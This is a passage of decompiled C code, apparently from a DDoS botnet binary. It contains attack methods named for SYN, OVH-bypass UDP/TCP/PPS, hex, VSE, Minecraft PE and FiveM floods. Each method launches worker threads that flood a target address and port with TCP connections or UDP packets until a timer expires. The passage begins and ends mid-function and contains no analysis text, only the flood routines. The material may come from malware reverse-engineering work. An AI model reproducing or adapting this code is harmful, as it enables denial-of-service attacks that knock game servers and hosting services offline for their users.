             (iVar11 = *(int *)param_1[5], iVar11 != 0)) goto LAB_000128c4;
          uVar4 = socket(2,1,0);
          if ((int)uVar4 < 0) break;
          uVar5 = __fcntl_time64(uVar4,3,0);
          __fcntl_time64(uVar4,4,uVar5 | 0x800);
          local_dc = 1;
          __setsockopt64(uVar4,6,1,&local_dc,4);
          __setsockopt64(uVar4,6,0xc,&local_dc,4);
          connect(uVar4,&local_c0,0x10);
          pvVar6 = memset(aiStack_b0,0,0x80);
          local_d0 = uVar2;
          aiStack_b0[(int)uVar4 >> 5] = 1 << (uVar4 & 0x1f);
          local_c8 = uVar2;
          iVar7 = __select64(uVar4 + 1,0,pvVar6,0,&local_d0);
          if (0 < iVar7) {
            local_d8[1] = 4;
            local_d8[0] = iVar11;
            __getsockopt64(uVar4,1,4,local_d8,local_d8 + 1);
          }
          close(uVar4);
          iVar3 = iVar3 + -1;
          if (iVar3 == 0) goto LAB_000128c4;
        }
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
LAB_000128c4:
      safe_pause_us(100);
      uVar12 = now_ms();
      uVar4 = (uint)((ulonglong)uVar12 >> 0x20);
    } while (uVar4 <= uVar9 && (uint)(uVar10 <= (uint)uVar12) <= uVar4 - uVar9);
  }
  return 0;
}

// ---- method_syn @ 00012900 ----

undefined4 method_syn(void *param_1)

{
  int iVar1;
  pthread_t *__ptr;
  undefined4 uVar2;
  pthread_t *ppVar3;
  pthread_t *ppVar4;
  size_t __nmemb;
  pthread_t *ppVar5;
  __start_routine *__start_routine;
  
  iVar1 = sys_cpu_count();
  __nmemb = iVar1 * 2;
  if (0x1f < (int)__nmemb) {
    __nmemb = 0x20;
  }
  if ((int)__nmemb < 4) {
    __nmemb = 4;
  }
  __ptr = (pthread_t *)calloc(__nmemb,4);
  if (__ptr == (pthread_t *)0x0) {
    uVar2 = 0xffffffff;
  }
  else {
    __start_routine = (__start_routine *)(DAT_00012964 + 0x12934);
    ppVar3 = __ptr;
    do {
      ppVar4 = ppVar3 + 1;
      pthread_create(ppVar3,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar3 = ppVar4;
      ppVar5 = __ptr;
    } while (ppVar4 != __ptr + __nmemb);
    do {
      ppVar3 = ppVar5 + 1;
      pthread_join(*ppVar5,(void **)0x0);
      ppVar5 = ppVar3;
    } while (ppVar3 != __ptr + __nmemb);
    free(__ptr);
    uVar2 = 0;
  }
  return uVar2;
}

// ---- tcp_worker @ 00012968 ----
undefined4 tcp_worker(undefined4 *param_1)

{
  longlong lVar1;
  undefined8 uVar2;
  int iVar3;
  hostent *phVar4;
  uint uVar5;
  pthread_t pVar6;
  uint uVar7;
  void *pvVar8;
  int iVar9;
  ssize_t sVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  undefined1 *puVar14;
  undefined8 uVar15;
  uint local_658 [3];
  int local_64c;
  undefined8 local_648;
  undefined8 local_640;
  sockaddr local_638;
  undefined1 auStack_628 [127];
  undefined1 uStack_5a9;
  undefined1 local_5a8 [1404];
  
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar12 = (uint)lVar1;
  uVar11 = (uint)((ulonglong)lVar1 >> 0x20);
  local_638.sa_family = 2;
  local_638.sa_data._0_2_ =
       (ushort)((param_1[1] & 0xff) << 8) | (ushort)((uint)param_1[1] >> 8) & 0xff;
  local_638.sa_data[2] = '\0';
  local_638.sa_data[3] = '\0';
  local_638.sa_data[4] = '\0';
  local_638.sa_data[5] = '\0';
  local_638.sa_data[6] = '\0';
  local_638.sa_data[7] = '\0';
  local_638.sa_data[8] = '\0';
  local_638.sa_data[9] = '\0';
  local_638.sa_data[10] = '\0';
  local_638.sa_data[0xb] = '\0';
  local_638.sa_data[0xc] = '\0';
  local_638.sa_data[0xd] = '\0';
  iVar3 = inet_pton(2,(char *)*param_1,local_638.sa_data + 2);
  if (iVar3 != 1) {
    phVar4 = gethostbyname((char *)*param_1);
    if (phVar4 == (hostent *)0x0) {
      return 0;
    }
    local_638.sa_data._2_4_ = *(undefined4 *)*phVar4->h_addr_list;
  }
  uVar2 = DAT_00012b40;
  uVar5 = __time64(0);
  pVar6 = pthread_self();
  local_658[0] = pVar6 ^ uVar5;
  uVar15 = now_ms();
  uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
  if (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11) {
    do {
      if (*(int *)param_1[5] != 0) {
        return 0;
      }
      iVar3 = 0x32;
      do {
        while( true ) {
          uVar15 = now_ms();
          uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
          if ((uVar11 < uVar5 || uVar5 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
             (iVar13 = *(int *)param_1[5], iVar13 != 0)) goto LAB_00012ad4;
          uVar5 = socket(2,1,0);
          if ((int)uVar5 < 0) break;
          uVar7 = __fcntl_time64(uVar5,3,0);
          __fcntl_time64(uVar5,4,uVar7 | 0x800);
          local_658[1] = 1;
          __setsockopt64(uVar5,6,1,local_658 + 1,4);
          __setsockopt64(uVar5,6,0xc,local_658 + 1,4);
          connect(uVar5,&local_638,0x10);
          pvVar8 = memset(auStack_628,0,0x80);
          local_648 = uVar2;
          *(int *)((int)pvVar8 + ((int)uVar5 >> 5) * 4) = 1 << (uVar5 & 0x1f);
          local_640 = uVar2;
          iVar9 = __select64(uVar5 + 1,0,pvVar8,0,&local_648);
          if (0 < iVar9) {
            local_64c = 4;
            local_658[2] = iVar13;
            iVar13 = __getsockopt64(uVar5,1,4,local_658 + 2,&local_64c);
            if ((-1 < iVar13) && (local_658[2] == 0)) {
              puVar14 = &uStack_5a9;
              do {
                iVar13 = rand_r(local_658);
                puVar14 = puVar14 + 1;
                *puVar14 = (char)iVar13;
              } while (puVar14 != local_5a8 + 0x577);
              do {
                uVar15 = now_ms();
                uVar7 = (uint)((ulonglong)uVar15 >> 0x20);
                if ((uVar11 < uVar7 || uVar7 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
                   (*(int *)param_1[5] != 0)) break;
                sVar10 = send(uVar5,local_5a8,0x578,0x4000);
              } while (0 < sVar10);
            }
          }
          close(uVar5);
          iVar3 = iVar3 + -1;
          if (iVar3 == 0) goto LAB_00012ad4;
        }
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
LAB_00012ad4:
      safe_pause_us(100);
      uVar15 = now_ms();
      uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
    } while (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11);
  }
  return 0;
}

// ---- udp_worker @ 00012b48 ----

undefined4 udp_worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_438;
  undefined1 auStack_428 [1028];
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_438);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x10;
        fill_random(auStack_428,0x400);
        do {
          sendto(__fd,auStack_428,0x400,0,&sStack_438,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(100);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_mix @ 00012bd4 ----

undefined4 method_mix(void *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  pthread_t *ppVar4;
  __start_routine *p_Var5;
  pthread_t apStack_50 [4];
  pthread_t apStack_40 [8];
  
  ppVar4 = apStack_50;
  iVar1 = workers_for(4);
  iVar2 = workers_for(8);
  if (iVar1 < 1) {
    if (iVar2 < 1) {
      return 0;
    }
LAB_00012c16:
    ppVar4 = apStack_40;
    iVar3 = 0;
    p_Var5 = (__start_routine *)(DAT_00012c7c + 0x12c24);
    do {
      iVar3 = iVar3 + 1;
      pthread_create(ppVar4,(pthread_attr_t *)0x0,p_Var5,param_1);
      ppVar4 = ppVar4 + 1;
    } while (iVar3 < iVar2);
    if (iVar1 < 1) goto LAB_00012c58;
  }
  else {
    iVar3 = 0;
    p_Var5 = (__start_routine *)(DAT_00012c78 + 0x12c00);
    do {
      iVar3 = iVar3 + 1;
      pthread_create(ppVar4,(pthread_attr_t *)0x0,p_Var5,param_1);
      ppVar4 = ppVar4 + 1;
    } while (iVar1 != iVar3);
    if (0 < iVar2) goto LAB_00012c16;
  }
  iVar3 = 0;
  ppVar4 = apStack_50;
  do {
    iVar3 = iVar3 + 1;
    pthread_join(*ppVar4,(void **)0x0);
    ppVar4 = ppVar4 + 1;
  } while (iVar3 < iVar1);
  if (iVar2 < 1) {
    return 0;
  }
LAB_00012c58:
  iVar1 = 0;
  ppVar4 = apStack_40;
  do {
    iVar1 = iVar1 + 1;
    pthread_join(*ppVar4,(void **)0x0);
    ppVar4 = ppVar4 + 1;
  } while (iVar2 != iVar1);
  return 0;
}

// ---- worker @ 00012c80 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_2038;
  undefined1 auStack_2028 [8196];
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_2038);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    fill_random(auStack_2028,0x2000);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 4;
        do {
          sendto(__fd,auStack_2028,0x2000,0,&sStack_2038,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(500);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_ovhudp @ 00012d14 ----

undefined4 method_ovhudp(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012d64 + 0x12d34);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00012d68 ----

longlong worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  ssize_t sVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  bool bVar8;
  undefined8 uVar9;
  undefined1 auStack_2020 [8192];
  
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar6 = (uint)lVar1;
  uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
  fill_random(auStack_2020,0x2000);
  while( true ) {
    uVar9 = now_ms();
    uVar4 = (uint)((ulonglong)uVar9 >> 0x20);
    bVar8 = uVar6 <= (uint)uVar9;
    uVar5 = (uVar4 - uVar3) - (uint)!bVar8;
    if (uVar3 < uVar4 || uVar4 - uVar3 < (uint)bVar8) break;
    while( true ) {
      if (*(int *)param_1[5] != 0) goto LAB_00012e08;
      __fd = tcp_socket_to(*param_1,param_1[1],3000);
      if (__fd < 0) break;
      iVar7 = 8;
      do {
        uVar9 = now_ms();
        uVar4 = (uint)((ulonglong)uVar9 >> 0x20);
        if (((uVar3 < uVar4 || uVar4 - uVar3 < (uint)(uVar6 <= (uint)uVar9)) ||
            (*(int *)param_1[5] != 0)) || (sVar2 = send(__fd,auStack_2020,0x2000,0x4000), sVar2 < 0)
           ) break;
        iVar7 = iVar7 + -1;
      } while (iVar7 != 0);
      close(__fd);
      safe_pause_us(500);
      uVar9 = now_ms();
      uVar4 = (uint)((ulonglong)uVar9 >> 0x20);
      bVar8 = uVar6 <= (uint)uVar9;
      uVar5 = (uVar4 - uVar3) - (uint)!bVar8;
      if (uVar3 < uVar4 || uVar4 - uVar3 < (uint)bVar8) goto LAB_00012e08;
    }
    safe_pause_us(5000);
  }
LAB_00012e08:
  return (ulonglong)uVar5 << 0x20;
}

// ---- method_ovhtcp @ 00012e1c ----

undefined4 method_ovhtcp(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_40 [8];
  
  ppVar2 = apStack_40;
  iVar1 = workers_for(8);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012e70 + 0x12e3e);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_40;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00012e74 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined8 uVar8;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar7 = (uint)lVar1;
    uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
    iVar6 = DAT_00012f14 + 0x12eb2;
    uVar8 = now_ms();
    uVar4 = (uint)((ulonglong)uVar8 >> 0x20);
    if (uVar4 <= uVar3 && (uint)(uVar7 <= (uint)uVar8) <= uVar4 - uVar3) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar5 = 0x40;
        do {
          iVar2 = rand();
          sendto(__fd,(void *)(iVar6 + (iVar2 % 6) * 2),1,0,&sStack_38,0x10);
          iVar5 = iVar5 + -1;
        } while (iVar5 != 0);
        safe_pause_us(500);
        uVar8 = now_ms();
        uVar4 = (uint)((ulonglong)uVar8 >> 0x20);
      } while (uVar4 <= uVar3 && (uint)(uVar7 <= (uint)uVar8) <= uVar4 - uVar3);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_ovhpps @ 00012f18 ----

undefined4 method_ovhpps(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012f68 + 0x12f38);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- udp_hex_worker @ 00012f6c ----

undefined4 udp_hex_worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  int iVar2;
  hostent *phVar3;
  uint uVar4;
  pthread_t pVar5;
  uint uVar6;
  char *pcVar7;
  uint uVar8;
  undefined8 uVar9;
  uint local_5b4;
  sockaddr local_5b0;
  char local_5a0 [1404];
  
  __fd = socket(2,2,0);
  if (__fd < 0) {
    return 0;
  }
  local_5b0.sa_data[2] = '\0';
  local_5b0.sa_data[3] = '\0';
  local_5b0.sa_data[4] = '\0';
  local_5b0.sa_data[5] = '\0';
  local_5b0.sa_data[6] = '\0';
  local_5b0.sa_data[7] = '\0';
  local_5b0.sa_data[8] = '\0';
  local_5b0.sa_data[9] = '\0';
  local_5b0.sa_data[10] = '\0';
  local_5b0.sa_data[0xb] = '\0';
  local_5b0.sa_data[0xc] = '\0';
  local_5b0.sa_data[0xd] = '\0';
  local_5b0.sa_family = 2;
  local_5b0.sa_data._0_2_ =
       (ushort)((param_1[1] & 0xff) << 8) | (ushort)((uint)param_1[1] >> 8) & 0xff;
  iVar2 = inet_pton(2,(char *)*param_1,local_5b0.sa_data + 2);
  if (iVar2 != 1) {
    phVar3 = gethostbyname((char *)*param_1);
    if (phVar3 == (hostent *)0x0) goto LAB_00013034;
    local_5b0.sa_data._2_4_ = *(undefined4 *)*phVar3->h_addr_list;
  }
  connect(__fd,&local_5b0,0x10);
  uVar4 = __time64(0);
  pVar5 = pthread_self();
  local_5b4 = pVar5 ^ uVar4;
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar8 = (uint)lVar1;
  uVar4 = (uint)((ulonglong)lVar1 >> 0x20);
  uVar9 = now_ms();
  uVar6 = (uint)((ulonglong)uVar9 >> 0x20);
  if (uVar6 <= uVar4 && (uint)(uVar8 <= (uint)uVar9) <= uVar6 - uVar4) {
    do {
      if (*(int *)param_1[5] != 0) break;
      pcVar7 = local_5b0.sa_data + 0xd;
      do {
        iVar2 = rand_r(&local_5b4);
        pcVar7 = pcVar7 + 1;
        *pcVar7 = (char)iVar2;
      } while (pcVar7 != local_5a0 + 0x577);
      send(__fd,local_5a0,0x578,0);
      uVar9 = now_ms();
      uVar6 = (uint)((ulonglong)uVar9 >> 0x20);
    } while (uVar6 <= uVar4 && (uint)(uVar8 <= (uint)uVar9) <= uVar6 - uVar4);
  }
LAB_00013034:
  close(__fd);
  return 0;
}

// ---- method_hex @ 00013044 ----

undefined4 method_hex(void *param_1)

{
  int iVar1;
  pthread_t *__ptr;
  undefined4 uVar2;
  pthread_t *ppVar3;
  pthread_t *ppVar4;
  size_t __nmemb;
  pthread_t *ppVar5;
  __start_routine *__start_routine;
  
  iVar1 = sys_cpu_count();
  __nmemb = iVar1 * 2;
  if (0x1f < (int)__nmemb) {
    __nmemb = 0x20;
  }
  if ((int)__nmemb < 4) {
    __nmemb = 4;
  }
  __ptr = (pthread_t *)calloc(__nmemb,4);
  if (__ptr == (pthread_t *)0x0) {
    uVar2 = 0xffffffff;
  }
  else {
    __start_routine = (__start_routine *)(DAT_000130a8 + 0x13078);
    ppVar3 = __ptr;
    do {
      ppVar4 = ppVar3 + 1;
      pthread_create(ppVar3,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar3 = ppVar4;
      ppVar5 = __ptr;
    } while (ppVar4 != __ptr + __nmemb);
    do {
      ppVar3 = ppVar5 + 1;
      pthread_join(*ppVar5,(void **)0x0);
      ppVar5 = ppVar3;
    } while (ppVar3 != __ptr + __nmemb);
    free(__ptr);
    uVar2 = 0;
  }
  return uVar2;
}

// ---- worker @ 000130ac ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  void *__buf;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    __buf = (void *)(DAT_0001312c + 0x130e0);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x18;
        do {
          sendto(__fd,__buf,8,0,&sStack_38,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(300);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_stdhex @ 00013130 ----

undefined4 method_stdhex(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00013180 + 0x13150);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00013184 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  void *__buf;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    __buf = (void *)(DAT_00013204 + 0x131b8);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x10;
        do {
          sendto(__fd,__buf,0x19,0,&sStack_38,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(500);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_vse @ 00013208 ----

undefined4 method_vse(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00013258 + 0x13228);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 0001325c ----

undefined4 worker(undefined4 *param_1)

{
  uint uVar1;
  longlong lVar2;
  int __fd;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  byte *pbVar10;
  undefined8 uVar11;
  sockaddr sStack_5c;
  byte local_4c;
  byte local_4b [8];
  undefined4 local_43;
  undefined4 local_3f;
  undefined4 local_3b;
  undefined4 local_37;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_5c);
  if (-1 < __fd) {
    lVar2 = now_ms();
    lVar2 = (longlong)(int)param_1[2] * 1000 + lVar2;
    uVar8 = (uint)lVar2;
    uVar3 = (uint)((ulonglong)lVar2 >> 0x20);
    memset(local_4b,0,0x20);
    local_4c = 1;
    uVar11 = now_ms();
    uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
    uVar5 = 0;
    pbVar10 = &local_4c;
    do {
      uVar9 = 0x20 - uVar5;
      uVar6 = uVar5 - 0x20;
      uVar1 = uVar5 & 0xff;
      uVar5 = uVar5 + 8;
      pbVar10 = pbVar10 + 1;
      *pbVar10 = (byte)((uint)uVar11 >> uVar1) | (byte)(uVar4 << (uVar9 & 0xff)) |
                 (byte)(uVar4 >> (uVar6 & 0xff));
    } while (uVar5 != 0x40);
    local_43 = *(undefined4 *)(DAT_00013330 + 0x132d4);
    local_3f = *(undefined4 *)(DAT_00013330 + 0x132d8);
    local_3b = *(undefined4 *)(DAT_00013330 + 0x132dc);
    local_37 = *(undefined4 *)(DAT_00013330 + 0x132e0);
    uVar11 = now_ms();
    uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
    if (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar11) <= uVar4 - uVar3) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar7 = 0x20;
        do {
          sendto(__fd,&local_4c,0x21,0,&sStack_5c,0x10);
          iVar7 = iVar7 + -1;
        } while (iVar7 != 0);
        safe_pause_us(200);
        uVar11 = now_ms();
        uVar4 = (uint)((ulonglong)uVar11 >> 0x20);
      } while (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar11) <= uVar4 - uVar3);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_mcpe @ 00013334 ----

undefined4 method_mcpe(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_40 [8];
  
  ppVar2 = apStack_40;
  iVar1 = workers_for(8);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00013388 + 0x13356);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_40;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 0001338c ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  void *__buf;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    __buf = (void *)(DAT_0001340c + 0x133c0);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x40;
        do {
          sendto(__fd,__buf,0xf,0,&sStack_38,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(0x32);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_fivem @ 00013410 ----

undefined4 method_fivem(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_40 [8];
  
  ppVar2 = apStack_40;
  iVar1 = workers_for(8);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00013464 + 0x13432);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_40;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00013468 ----

undefined4 worker(undefined4 *param_1)

{
  uint uVar1;
  longlong lVar2;
  int __fd;
  uint uVar3;
  uint uVar4;
